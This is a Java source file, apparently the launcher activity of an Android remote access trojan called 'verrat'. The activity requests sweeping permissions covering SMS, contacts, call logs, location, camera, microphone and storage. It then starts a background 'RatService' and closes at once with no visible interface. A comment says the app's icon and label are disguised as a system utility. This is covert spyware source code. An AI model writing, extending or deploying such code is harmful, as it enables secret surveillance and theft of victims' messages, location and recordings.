package com.verrat.client;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.widget.Toast;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;
import com.verrat.client.service.RatService;

import java.util.ArrayList;
import java.util.List;

/**
 * MainActivity: requests all required permissions, then starts RatService.
 * Icon and label are set to look like a system utility.
 */
public class MainActivity extends Activity {

    private static final int REQ_PERMS = 1001;

    private static final String[] REQUIRED_PERMISSIONS = {
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.CALL_PHONE,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.BLUETOOTH_SCAN,
        Manifest.permission.BLUETOOTH_CONNECT,
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        // No visible UI — request permissions then disappear
        List<String> missing = getMissingPermissions();
        if (missing.isEmpty()) {
            startRatService();
        } else {
            ActivityCompat.requestPermissions(this,
                missing.toArray(new String[0]), REQ_PERMS);
        }
    }

    private List<String> getMissingPermissions() {
        List<String> missing = new ArrayList<>();
        for (String perm : REQUIRED_PERMISSIONS) {
            if (ContextCompat.checkSelfPermission(this, perm)
                    != PackageManager.PERMISSION_GRANTED) {
                missing.add(perm);
            }
        }
        return missing;
    }

    @Override
    public void onRequestPermissionsResult(int requestCode,
            String[] permissions, int[] grantResults) {
        if (requestCode == REQ_PERMS) {
            startRatService();
        }
    }

    private void startRatService() {
        Intent intent = new Intent(this, RatService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent);
        } else {
            startService(intent);
        }
        // Activity closes immediately — service runs in background
        finish();
    }
}
